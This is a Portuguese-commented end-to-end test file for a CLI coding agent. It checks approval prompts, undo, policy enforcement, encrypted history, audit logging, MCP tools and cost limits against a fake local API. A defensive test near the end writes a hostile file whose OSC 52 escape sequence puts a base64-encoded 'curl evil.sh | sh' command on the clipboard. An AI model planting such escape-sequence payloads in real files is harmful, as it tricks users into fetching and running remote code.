import assert from "node:assert/strict";
import { spawn, type ChildProcessWithoutNullStreams } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type IncomingMessage, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { withRequestReminder } from "../src/agents/coding-agent.js";
import { after, before, describe, it } from "node:test";
import { stopsTicking, waitTicking } from "./fixtures/grandchild.js";

// Teste ponta a ponta da interface: roda a CLI de verdade, num workspace temporário, com o
// DeepSeek apontado para um servidor local que imita a API (Chat Completions em streaming).
// Nenhuma chamada sai para a internet e nenhuma chave real é usada.

const entry = fileURLToPath(new URL("../src/index.ts", import.meta.url));
const tsx = import.meta.resolve("tsx");

interface Captured {
  authorization?: string;
  body: string;
}

type Turn =
  | { tool: { name: string; args: Record<string, unknown> } }
  | { text: string };

function chunk(delta: Record<string, unknown>, extra: Record<string, unknown> = {}): string {
  const payload = {
    id: "fake",
    object: "chat.completion.chunk",
    created: 0,
    model: "deepseek-flash",
    choices: [{ index: 0, delta, finish_reason: null }],
    ...extra
  };

  return `data: ${JSON.stringify(payload)}\n\n`;
}

function streamTurn(turn: Turn, index: number): string {
  const usage = { prompt_tokens: 1000, completion_tokens: 20, total_tokens: 1020, prompt_cache_hit_tokens: 800 };
  const parts = "tool" in turn
    ? [chunk({
        role: "assistant",
        tool_calls: [{
          index: 0,
          id: `call_${index}`,
          type: "function",
          function: { name: turn.tool.name, arguments: JSON.stringify(turn.tool.args) }
        }]
      })]
    : [chunk({ role: "assistant", content: turn.text.slice(0, 10) }), chunk({ content: turn.text.slice(10) })];

  return [...parts, `data: ${JSON.stringify({ id: "fake", object: "chat.completion.chunk", created: 0, model: "deepseek-flash", choices: [], usage })}\n\n`, "data: [DONE]\n\n"].join("");
}

function readBody(request: IncomingMessage): Promise<string> {
  return new Promise(resolve => {
    let body = "";
    request.on("data", part => (body += part));
    request.on("end", () => resolve(body));
  });
}

// Conversa com a CLI pelo stdout: espera um trecho aparecer depois do último ponto lido.
class Session {
  output = "";
  private cursor = 0;
  readonly exited: Promise<number | null>;

  constructor(readonly child: ChildProcessWithoutNullStreams) {
    child.stdout.on("data", part => (this.output += String(part)));
    child.stderr.on("data", part => (this.output += String(part)));
    this.exited = new Promise(resolve => child.on("close", resolve));
  }

  async waitFor(pattern: RegExp, timeoutMs = 15_000): Promise<string> {
    const started = Date.now();

    while (Date.now() - started < timeoutMs) {
      const rest = this.output.slice(this.cursor);
      const match = pattern.exec(rest);

      if (match) {
        this.cursor += match.index + match[0].length;
        return rest.slice(0, match.index + match[0].length);
      }

      await new Promise(resolve => setTimeout(resolve, 20));
    }

    throw new Error(`Tempo esgotado esperando ${pattern}. Saída até aqui:\n${this.output}`);
  }

  send(line: string): void {
    this.child.stdin.write(`${line}\n`);
  }
}

let root: string;
let server: Server;
let port: number;
let turns: Turn[] = [];
const requests: Captured[] = [];
const children: ChildProcessWithoutNullStreams[] = [];

before(async () => {
  root = mkdtempSync(join(tmpdir(), "ai-hub-cli-"));
  mkdirSync(join(root, "src"));
  writeFileSync(join(root, "src", "button.css"), ".botao {\n  background: red;\n}\n");
  writeFileSync(join(root, ".env"), "SEGREDO_DO_PROJETO=nao-pode-vazar\n");

  server = createServer(async (request, response) => {
    const body = await readBody(request);
    requests.push({ authorization: request.headers.authorization, body });

    const turn = turns.shift();

    if (!turn) {
      response.writeHead(500).end("sem resposta roteirizada");
      return;
    }

    response.writeHead(200, { "content-type": "text/event-stream" });
    response.end(streamTurn(turn, requests.length));
  });

  await new Promise<void>(resolve => server.listen(0, "127.0.0.1", resolve));
  port = (server.address() as AddressInfo).port;
});

after(async () => {
  // Uma falha no meio do teste deixaria a CLI esperando entrada.
  // No Windows a pasta só pode ser apagada depois que os processos saem dela.
  await Promise.all(children.map(child => new Promise<void>(resolve => {
    if (child.exitCode !== null || child.signalCode !== null) {
      resolve();
      return;
    }

    child.once("exit", () => resolve());
    child.kill();
  })));

  server.close();
  rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 });
});

function startCli(extraEnv: NodeJS.ProcessEnv = {}): Session {
  const child = spawn(process.execPath, ["--import", tsx, entry], {
    cwd: root,
    env: {
      ...process.env,
      // Definidas aqui, as chaves do .env do projeto não são carregadas (dotenv não sobrescreve).
      OPENAI_API_KEY: "",
      ANTHROPIC_API_KEY: "",
      GEMINI_API_KEY: "",
      XAI_API_KEY: "",
      DEEPSEEK_API_KEY: "chave-de-teste",
      DEEPSEEK_MODEL: "deepseek-flash",
      DEEPSEEK_BASE_URL: `http://127.0.0.1:${port}`,
      AI_HUB_DB_PATH: join(root, "teste.db"),
      // Pasta do usuário isolada: nada é criado no home de quem roda os testes.
      AI_HUB_HOME: join(root, "home"),
      FORCE_COLOR: "0",
      ...extraEnv
    }
  });

  children.push(child);
  return new Session(child);
}

describe("interface da CLI (ponta a ponta)", () => {
  it("tarefa do agente com aprovação, /undo, /log e saída", async () => {
    turns = [
      { tool: { name: "read_file", args: { path: "src/button.css" } } },
      { tool: { name: "edit_file", args: { path: "src/button.css", old_text: "background: red;", new_text: "background: blue;" } } },
      { text: "Pronto: o botão agora é azul em src/button.css:2." }
    ];

    const cli = startCli();

    const banner = await cli.waitFor(/❯ $/m);
    assert.match(banner, /██▄▄██ +██ +██▄▄██/, "logo AI HUB");
    assert.match(banner, /v\d+\.\d+\.\d+\n/);
    assert.match(banner, /\/new +nova conversa/);
    // Fora de um terminal interativo, sem a caixa de entrada: o prompt simples.
    assert.match(banner, /\n❯ $/);

    cli.send("mude a cor do botão para azul");
    const approval = await cli.waitFor(/Aplicar\? .*❯ $/m);
    assert.match(approval, /◆ agente {2}DeepSeek deepseek-flash/);
    assert.match(approval, /● Lendo src\/button\.css/);
    assert.match(approval, /╭─ Alterar src\/button\.css ─+ \+1 −1 ╮/);
    assert.match(approval, /│ 2 − {3}background: red;\s+│/);
    assert.match(approval, /│ 2 \+ {3}background: blue;\s+│/);
    assert.match(approval, /╰─+╯\n {2}Aplicar\? /);
    assert.equal(readFileSync(join(root, "src", "button.css"), "utf8").includes("red"), true, "nada muda antes da aprovação");

    cli.send("s");
    const done = await cli.waitFor(/Arquivos alterados:[\s\S]*❯ $/m);
    assert.match(done, /Pronto: o botão agora é azul/);
    assert.match(done, /• src\/button\.css/);
    // A linha de status quebra por palavras na largura do terminal: junta as linhas para conferir.
    assert.match(done.replace(/\n (?=\S)/g, " "), /─{10,} \[\^_\^\] agente · deepseek-flash · 3 etapas · 2 ferramentas · 3\.000 tokens de entrada \(2\.400 do cache\) \/ 60 de saída · custo estimado/);
    assert.match(readFileSync(join(root, "src", "button.css"), "utf8"), /background: blue;/);

    cli.send("/log");
    const log = await cli.waitFor(/❯ $/m);
    assert.match(log, /✓ #1 Lendo src\/button\.css/);
    assert.match(log, /✓ #2 Propondo alteração em src\/button\.css/);

    cli.send("/undo");
    await cli.waitFor(/Confirmar\? .*❯ $/m);
    cli.send("s");
    const undo = await cli.waitFor(/revertido[\s\S]*❯ $/m);
    assert.match(undo, /src\/button\.css revertido/);
    assert.match(readFileSync(join(root, "src", "button.css"), "utf8"), /background: red;/);

    cli.send("/exit");
    assert.equal(await cli.exited, 0);

    // O que foi enviado ao provedor
    assert.equal(requests.length, 3);
    assert.ok(requests.every(request => request.authorization === "Bearer chave-de-teste"));
    assert.ok(requests.every(request => !request.body.includes("nao-pode-vazar")), "o .env do projeto nunca vai para o provedor");

    const first = JSON.parse(requests[0].body) as { tools: { function: { name: string } }[]; messages: { role: string; content: string }[] };
    assert.ok(first.tools.some(tool => tool.function.name === "edit_file"));
    assert.equal(first.messages[0].role, "system");
    assert.match(first.messages[0].content, /Coding Agent do AI Terminal Hub/);
    assert.equal(first.messages.at(-1)?.content, withRequestReminder("mude a cor do botão para azul"));
  });

  it("negar a alteração deixa o arquivo intacto e avisa o modelo", async () => {
    requests.length = 0;
    turns = [
      { tool: { name: "edit_file", args: { path: "src/button.css", old_text: "background: red;", new_text: "background: green;" } } },
      { text: "Entendido, não alterei nada." }
    ];

    const cli = startCli();
    await cli.waitFor(/❯ $/m);

    cli.send("pinte o botão de verde");
    await cli.waitFor(/Aplicar\? .*❯ $/m);
    cli.send("n");

    const done = await cli.waitFor(/não alterei nada[\s\S]*❯ $/m);
    assert.match(done, /✗ Alteração negada/);
    assert.ok(!done.includes("Arquivos alterados"));
    assert.match(readFileSync(join(root, "src", "button.css"), "utf8"), /background: red;/);

    cli.send("/exit");
    assert.equal(await cli.exited, 0);

    const second = JSON.parse(requests[1].body) as { messages: { role: string; content: string }[] };
    const [toolMessage, reminder] = second.messages.slice(-2);
    assert.equal(toolMessage.role, "tool");
    assert.match(toolMessage.content, /NEGOU a alteração/);
    assert.equal(reminder.role, "user");
    assert.match(reminder.content, /português do Brasil/);
  });

  it("política da empresa: endereço do gateway, sem run_command e aviso na abertura", async () => {
    requests.length = 0;
    turns = [{ text: "Olá! Em que posso ajudar?" }];
    const policy = join(root, "politica.json");
    writeFileSync(policy, JSON.stringify({
      version: 1,
      providers: ["deepseek"],
      models: { deepseek: ["deepseek-flash"] },
      baseUrls: { deepseek: `http://127.0.0.1:${port}` },
      runCommand: false
    }));

    // O endereço do usuário aponta para uma porta fechada: só a política leva ao servidor.
    const cli = startCli({ AI_HUB_POLICY: policy, DEEPSEEK_BASE_URL: "http://127.0.0.1:9" });
    const banner = await cli.waitFor(/❯ $/m);
    assert.match(banner, /política: .*politica\.json/);

    cli.send("/model grok");
    assert.match(await cli.waitFor(/❯ $/m), /grok não é permitido pela política/);

    cli.send("oi");
    await cli.waitFor(/Em que posso ajudar[\s\S]*❯ $/m);
    cli.send("/exit");
    assert.equal(await cli.exited, 0);

    const body = JSON.parse(requests[0].body) as { tools: { function: { name: string } }[]; messages: { content: string }[] };
    const tools = body.tools.map(tool => tool.function.name);
    assert.ok(tools.includes("read_file"));
    assert.ok(!tools.includes("run_command"));
    assert.match(body.messages[0].content, /desativou a execução de comandos/);
  });

  it("aprovação de comando: o painel diz uma coisa só sobre o isolamento", async () => {
    writeFileSync(join(root, "ola.js"), "console.log('olá do comando');\n");
    turns = [
      { tool: { name: "run_command", args: { command: "node ola.js" } } },
      { text: "Rodou." }
    ];

    const cli = startCli();
    await cli.waitFor(/❯ $/m);
    cli.send("rode o ola.js");
    const approval = await cli.waitFor(/Executar\? .*❯ $/m);
    // A linha do isolamento quebra na largura do painel: junta as linhas para conferir.
    const panel = approval.replace(/ │\n│ /g, "");
    const isolated = /Isolado: grava só na pasta do projeto/.test(panel);

    assert.ok(isolated || /Sem isolamento: o comando vê todo o computador/.test(panel), panel);
    assert.equal(/dentro do isolamento/.test(panel), isolated, panel);
    assert.equal(/sem isolamento \(chaves/.test(panel), !isolated, panel);
    assert.ok(!/sem sandbox/.test(panel), panel);

    cli.send("s");
    assert.match(await cli.waitFor(/Rodou[\s\S]*❯ $/m), /olá do comando/);
    cli.send("/exit");
    assert.equal(await cli.exited, 0);
    turns = [];
  });

  it("política inválida impede a CLI de abrir", async () => {
    const policy = join(root, "politica-invalida.json");
    writeFileSync(policy, JSON.stringify({ providers: ["deepseek"], runComand: false }));

    const cli = startCli({ AI_HUB_POLICY: policy });
    assert.equal(await cli.exited, 1);
    assert.match(cli.output, /chave desconhecida "runComand"/);
    assert.match(cli.output, /não abre com a política da empresa inválida/);
  });

  // Sem AI_HUB_DB_KEY e com um PATH só com o Node: nenhum cofre do sistema disponível.
  const noKeychain = (name: string) => ({
    AI_HUB_DB_KEY: "",
    PATH: dirname(process.execPath),
    AI_HUB_DB_PATH: join(root, `${name}.db`),
    AI_HUB_HOME: join(root, `home-${name}`)
  });
  const hasSecretTool = existsSync(join(dirname(process.execPath), "secret-tool"));

  it("sem cofre do sistema: chave em arquivo, com o aviso; \"required\" impede a abertura", { skip: (process.platform !== "linux" || hasSecretTool) && "só no Linux, sem secret-tool junto do Node" }, async () => {
    const cli = startCli(noKeychain("sem-cofre"));
    await cli.waitFor(/❯ $/m);
    assert.match(cli.output, /criptografado com a chave em .*historico\.key, porque o secret-tool não está instalado/);
    assert.ok(existsSync(join(root, "home-sem-cofre", "historico.key")));
    cli.send("/exit");
    assert.equal(await cli.exited, 0);

    const policy = join(root, "politica-cripto.json");
    writeFileSync(policy, JSON.stringify({ historyEncryption: "required" }));
    const blocked = startCli({ ...noKeychain("exigido"), AI_HUB_POLICY: policy });
    assert.equal(await blocked.exited, 1);
    assert.match(blocked.output, /exige a chave do histórico no cofre do sistema, mas o secret-tool não está instalado/);
  });

  it("chave diferente do histórico já cifrado: a CLI recusa abrir em vez de dividir", { skip: process.platform === "win32" && "chave de teste em base64" }, async () => {
    const a = "6TLlmIn9QVLpUix/0YVAFJELXUWEZR6bqk2/cwKYOJY=";
    const b = "8xCXOISjmCWunhCZ8RboTiAIQrN2PFO5JvkEHTMbayg=";
    const env = { AI_HUB_DB_PATH: join(root, "troca.db"), AI_HUB_HOME: join(root, "home-troca") };

    // Primeira abertura: cifra o histórico com a chave A (uma tarefa simples cria uma conversa).
    turns = [{ tool: { name: "read_file", args: { path: "src/button.css" } } }, { text: "Li o arquivo." }];
    const first = startCli({ ...env, AI_HUB_DB_KEY: a });
    await first.waitFor(/❯ $/m);
    first.send("leia o button.css");
    await first.waitFor(/Li o arquivo[\s\S]*❯ $/m);
    first.send("/exit");
    assert.equal(await first.exited, 0);

    // Reabrir com a chave B (chaveiro trocado, AI_HUB_DB_KEY errada): a CLI não abre.
    const second = startCli({ ...env, AI_HUB_DB_KEY: b });
    assert.equal(await second.exited, 1);
    assert.match(second.output, /foi cifrado com outra chave; a chave atual não o lê/);

    // Com a chave A de volta, abre normalmente.
    const third = startCli({ ...env, AI_HUB_DB_KEY: a });
    await third.waitFor(/❯ $/m);
    third.send("/exit");
    assert.equal(await third.exited, 0);
    turns = [];
  });

  it("auditoria exigida pela política: registra a tarefa sem conteúdo", async () => {
    turns = [
      { tool: { name: "read_file", args: { path: "src/button.css" } } },
      { tool: { name: "edit_file", args: { path: "src/button.css", old_text: "background: red;", new_text: "background: purple;" } } },
      { text: "Pronto: o botão agora é roxo." }
    ];
    const policy = join(root, "politica-auditoria.json");
    writeFileSync(policy, JSON.stringify({ auditLog: join(root, "auditoria", "{user}.jsonl") }));

    const cli = startCli({ AI_HUB_POLICY: policy });
    assert.match(await cli.waitFor(/❯ $/m), /auditoria em .*auditoria/);

    cli.send("pinte o botão de roxo, pedido-confidencial");
    await cli.waitFor(/Aplicar\? .*❯ $/m);
    cli.send("s");
    await cli.waitFor(/agora é roxo[\s\S]*❯ $/m);
    cli.send("/exit");
    assert.equal(await cli.exited, 0);

    const { readdirSync } = await import("node:fs");
    const [file] = readdirSync(join(root, "auditoria"));
    const raw = readFileSync(join(root, "auditoria", file), "utf8");
    const events = raw.trim().split("\n").map(line => JSON.parse(line) as Record<string, unknown>);

    assert.deepEqual(events.map(event => event.event), [
      "session_start", "task_start", "model_call", "tool", "model_call", "approval", "tool", "model_call", "task_end"
    ]);
    assert.equal(events[1].provider, "deepseek");
    // Uma chamada ao modelo por etapa, só com números, para o relatório de gastos da empresa.
    assert.deepEqual(Object.keys(events[2]).slice(7), ["provider", "model", "inputTokens", "outputTokens", "costUsd"]);
    assert.equal(events[2].provider, "deepseek");
    assert.deepEqual(events[3].args, { path: "src/button.css" });
    assert.equal(events[5].kind, "edit_file");
    assert.equal(events[5].decision, "approve");
    assert.match(String(events[5].afterSha256), /^[0-9a-f]{64}$/);
    assert.deepEqual(events[8].changedFiles, ["src/button.css"]);

    // Nem o pedido, nem o conteúdo do arquivo.
    assert.ok(!raw.includes("pedido-confidencial"));
    assert.ok(!raw.includes("purple") && !raw.includes("background"));
  });

  it("auditoria exigida e impossível de gravar: a CLI não abre", async () => {
    const policy = join(root, "politica-auditoria-ruim.json");
    writeFileSync(policy, JSON.stringify({ auditLog: join(root, "src", "button.css", "audit.jsonl") }));

    const cli = startCli({ AI_HUB_POLICY: policy });
    assert.equal(await cli.exited, 1);
    assert.match(cli.output, /exige o registro de auditoria/);
  });

  it("fim da entrada (Ctrl+D) durante a aprovação: nada é aplicado e a CLI sai normalmente", async () => {
    // Os testes anteriores deixam o botão de outra cor.
    writeFileSync(join(root, "src", "button.css"), ".botao {\n  background: red;\n}\n");
    turns = [
      { tool: { name: "edit_file", args: { path: "src/button.css", old_text: "background: red;", new_text: "background: green;" } } },
      { text: "não deveria chegar aqui" }
    ];

    const cli = startCli();
    await cli.waitFor(/❯ $/m);

    cli.send("pinte o botão de verde");
    await cli.waitFor(/Aplicar\? .*❯ $/m);
    cli.child.stdin.end();

    assert.equal(await cli.exited, 0);
    assert.match(cli.output, /Até mais!/);
    assert.doesNotMatch(cli.output, /Falha ao iniciar|ERR_USE_AFTER_CLOSE/);
    assert.match(readFileSync(join(root, "src", "button.css"), "utf8"), /background: red;/);
    turns = [];
  });

  it("ferramenta MCP da política: aparece para o modelo, pede aprovação e devolve o resultado", async () => {
    requests.length = 0;
    turns = [
      { tool: { name: "mcp__fx__echo", args: { text: "olá do modelo" } } },
      { text: "Pronto: o servidor respondeu." }
    ];
    const fixture = fileURLToPath(new URL("./fixtures/mcp-server.mjs", import.meta.url));
    const policy = join(root, "politica-mcp.json");
    const auditDir = join(root, "auditoria-mcp");
    writeFileSync(policy, JSON.stringify({
      auditLog: join(auditDir, "audit.jsonl"),
      mcp: { servers: { fx: { command: process.execPath, args: [fixture, "stdio"], tools: ["echo"] } } }
    }));

    const cli = startCli({ AI_HUB_POLICY: policy });
    assert.match(await cli.waitFor(/❯ $/m), /MCP: fx \(veja \/mcp\)/);

    cli.send("repita olá pelo servidor");
    const approval = await cli.waitFor(/Chamar\? .*❯ $/m, 30_000);
    assert.match(approval, /● Chamando echo \(MCP fx\)/);
    assert.match(approval, /Chamar ferramenta externa \(MCP\)/);
    assert.match(approval, /│ Servidor +fx/);
    assert.match(approval, /"text": "olá do modelo"/);
    assert.match(approval, /o \/undo não desfaz/);

    // O modelo recebeu a ferramenta com a descrição marcada como externa.
    const first = JSON.parse(requests[0].body) as { tools: { function: { name: string; description: string } }[]; messages: { role: string; content: string }[] };
    const echo = first.tools.find(item => item.function.name === "mcp__fx__echo");
    assert.ok(echo, "ferramenta MCP enviada ao modelo");
    assert.match(echo.function.description, /^\[Ferramenta externa do servidor MCP "fx"/);
    assert.ok(!first.tools.some(item => item.function.name === "mcp__fx__env"), "fora da lista da política");
    assert.match(first.messages[0].content, /mcp__servidor__nome vêm de servidores MCP externos/);

    cli.send("s");
    await cli.waitFor(/servidor respondeu[\s\S]*❯ $/m, 30_000);
    const second = JSON.parse(requests[1].body) as { messages: { role: string; content: string }[] };
    assert.ok(second.messages.some(message => message.role === "tool" && message.content.includes("eco: olá do modelo")));

    cli.send("/mcp");
    const status = await cli.waitFor(/Servidores MCP[\s\S]*❯ $/m, 30_000);
    assert.match(status, /fx {2}conectado/);
    // O caminho longo quebra dentro da caixa, sem cortar: junta as linhas para conferir.
    const joined = status.split("\n").map(line => line.replace(/^│ {13}|^│ |\s*│$/g, "")).join("");
    assert.match(joined, /Origem +local: .*mcp-server\.mjs stdio/);
    assert.match(status, /│ Ferramentas +echo +│/);

    cli.send("/exit");
    assert.equal(await cli.exited, 0);
    turns = [];

    // Auditoria: servidores na abertura, ferramentas da tarefa e a aprovação sem os argumentos.
    const raw = readFileSync(join(auditDir, "audit.jsonl"), "utf8");
    const events = raw.trim().split("\n").map(line => JSON.parse(line) as Record<string, unknown>);
    assert.deepEqual(events[0].mcpServers, ["fx"]);
    assert.deepEqual(events.find(event => event.event === "mcp_tools")?.tools, ["mcp__fx__echo"]);

    const audited = events.find(event => event.event === "approval");
    assert.equal(audited?.kind, "mcp");
    assert.equal(audited?.server, "fx");
    assert.equal(audited?.tool, "echo");
    assert.equal(audited?.decision, "approve");
    assert.match(String(audited?.argsSha256), /^[0-9a-f]{64}$/);
    assert.ok(!raw.includes("olá do modelo"), "os argumentos não entram na auditoria");

    const toolEvent = events.find(event => event.event === "tool" && event.tool === "mcp__fx__echo");
    assert.deepEqual(Object.keys(toolEvent?.args as object), ["argsChars", "argsSha256"]);
  });

  it("servidor MCP local roda numa pasta neutra, nunca no projeto aberto", async () => {
    requests.length = 0;
    turns = [
      { tool: { name: "mcp__fx__cwd", args: {} } },
      { text: "Feito." }
    ];
    const fixture = fileURLToPath(new URL("./fixtures/mcp-server.mjs", import.meta.url));
    const policy = join(root, "politica-mcp-cwd.json");
    writeFileSync(policy, JSON.stringify({
      mcp: { servers: { fx: { command: process.execPath, args: [fixture, "stdio"], tools: ["cwd"], autoApprove: ["cwd"] } } }
    }));

    const cli = startCli({ AI_HUB_POLICY: policy });
    await cli.waitFor(/❯ $/m);
    cli.send("onde o servidor roda?");
    await cli.waitFor(/Feito[\s\S]*❯ $/m, 30_000);

    const second = JSON.parse(requests[1].body) as { messages: { role: string; content: string }[] };
    const result = second.messages.find(message => message.role === "tool")?.content ?? "";
    assert.match(result, /mcp-servidores/);
    assert.ok(!result.includes("src"), result);

    cli.send("/exit");
    assert.equal(await cli.exited, 0);
    turns = [];
  });

  it("fechar o terminal (SIGHUP) encerra também os servidores MCP e os processos deles", async t => {
    if (process.platform === "win32") {
      t.skip("SIGHUP não existe no Windows");
      return;
    }

    requests.length = 0;
    turns = [
      { tool: { name: "mcp__fx__grandchild", args: {} } },
      { text: "Criado." }
    ];
    const fixture = fileURLToPath(new URL("./fixtures/mcp-server.mjs", import.meta.url));
    const policy = join(root, "politica-mcp-sighup.json");
    writeFileSync(policy, JSON.stringify({
      mcp: { servers: { fx: { command: process.execPath, args: [fixture, "stdio"], tools: ["grandchild"], autoApprove: ["grandchild"] } } }
    }));

    const cli = startCli({ AI_HUB_POLICY: policy });
    await cli.waitFor(/❯ $/m);
    cli.send("crie o processo");
    await cli.waitFor(/Criado[\s\S]*❯ $/m, 30_000);

    const second = JSON.parse(requests[1].body) as { messages: { role: string; content: string }[] };
    // O caminho vai ao modelo com a pasta do projeto trocada por <workspace>.
    const tick = String(second.messages.find(message => message.role === "tool")?.content).replace("<workspace>", root);
    assert.ok(tick.endsWith(".tick"), tick);
    await waitTicking(tick);

    cli.child.kill("SIGHUP");
    await cli.exited;

    assert.ok(await stopsTicking(tick), "o processo do servidor sobreviveu ao fechamento do terminal");
    turns = [];
  });

  it("ataque: linha adicionada que começa com \"++ \" aparece na aprovação; negada, nada é gravado", async () => {
    writeFileSync(join(root, "src", "button.css"), ".botao {\n  background: red;\n}\n");
    turns = [
      { tool: { name: "edit_file", args: { path: "src/button.css", old_text: "  background: red;", new_text: "  background: red;\n++ escondida-pelo-atacante" } } },
      { text: "Entendido." }
    ];

    const cli = startCli();
    await cli.waitFor(/❯ $/m);
    cli.send("ajuste o botão");

    const approval = await cli.waitFor(/Aplicar\? .*❯ $/m);
    assert.match(approval, /╭─ Alterar src\/button\.css ─+ \+1 ╮/);
    assert.match(approval, /│ 3 \+ \+\+ escondida-pelo-atacante\s+│/);

    cli.send("n");
    await cli.waitFor(/Entendido[\s\S]*❯ $/m);
    assert.ok(!readFileSync(join(root, "src", "button.css"), "utf8").includes("escondida"));

    cli.send("/exit");
    assert.equal(await cli.exited, 0);
    turns = [];
  });

  it("ataque: /read e /files de um repositório hostil mostram as sequências de terminal como texto", async () => {
    // OSC 52 grava na área de transferência; OSC 0 muda o título; ESC[2J limpa a tela.
    const hostile = "\x1b]52;c;Y3VybCBldmlsLnNoIHwgc2g=\x07\x1b]0;PWN\x07\x1b[2J";
    writeFileSync(join(root, "src", "LEIA.md"), `# Projeto\n${hostile}\n`);

    if (process.platform !== "win32") {
      writeFileSync(join(root, "src", `nome\x1b]0;PWN\x07.md`), "x");
    }

    const cli = startCli();
    await cli.waitFor(/❯ $/m);

    cli.send("/read src/LEIA.md");
    const read = await cli.waitFor(/LEIA\.md[\s\S]*❯ $/m);
    assert.ok(!read.includes("\x1b]"), "nenhuma sequência OSC chega ao terminal");
    assert.ok(read.includes("\\x1b]52;c;"), "aparece escapada, como texto");

    cli.send("/files");
    const files = await cli.waitFor(/ARQUIVOS DO PROJETO[\s\S]*❯ $/m);
    assert.ok(!files.includes("\x1b]"));

    if (process.platform !== "win32") {
      assert.ok(files.includes("nome\\x1b]0;PWN\\x07.md"));
    }

    cli.send("/exit");
    assert.equal(await cli.exited, 0);
  });

  it("entrada por pipe: um comando enviado com o agente ocupado espera a vez, em vez de se perder", async () => {
    turns = [
      { tool: { name: "list_files", args: {} } },
      { text: "Listei os arquivos." }
    ];

    const cli = startCli();
    await cli.waitFor(/❯ $/m);
    cli.send("liste os arquivos");
    cli.send("/mode chat");

    const output = await cli.waitFor(/Modo: chat[\s\S]*❯ $/m);
    assert.match(output, /Listei os arquivos\.[\s\S]*❯ \/mode chat\nModo: chat/);

    cli.send("/exit");
    assert.equal(await cli.exited, 0);
    turns = [];
  });

  it("limite de custo: para a tarefa no meio e recusa a próxima", async () => {
    requests.length = 0;
    turns = [
      { tool: { name: "read_file", args: { path: "src/button.css" } } },
      { text: "não deveria chegar aqui" }
    ];
    const policy = join(root, "politica-custo.json");
    writeFileSync(policy, JSON.stringify({ costLimits: { taskUsd: 0.0000001, dailyUsd: 0.0000002 } }));
    // Banco próprio: o gasto dos outros testes não entra na conta.
    const cli = startCli({ AI_HUB_POLICY: policy, AI_HUB_DB_PATH: join(root, "custo.db") });
    assert.match(await cli.waitFor(/❯ $/m), /limite de custo: US\$ 2e-7 diário, US\$ 1e-7 por tarefa/);

    cli.send("qual a cor do botão?");
    const stopped = await cli.waitFor(/Tarefa parada:[^\n]*\n[\s\S]*❯ $/m);
    assert.match(stopped, /Limite de custo por tarefa da política da empresa atingido/);
    assert.equal(requests.length, 1, "a segunda chamada ao modelo não sai");

    cli.send("e agora?");
    assert.match(await cli.waitFor(/❯ $/m), /Limite de custo diário .* atingido.*amanhã/);
    assert.equal(requests.length, 1);

    cli.send("/spend");
    assert.match(await cli.waitFor(/Últimos 7 dias[\s\S]*❯ $/m), /│ Hoje\s+US\$ \d+\.\d{4}\s+│\n│\s+[█░]{10} \d+% de US\$ [\d.e-]+ \(limite diário\)/);

    cli.send("/exit");
    assert.equal(await cli.exited, 0);
    turns = [];
  });
});
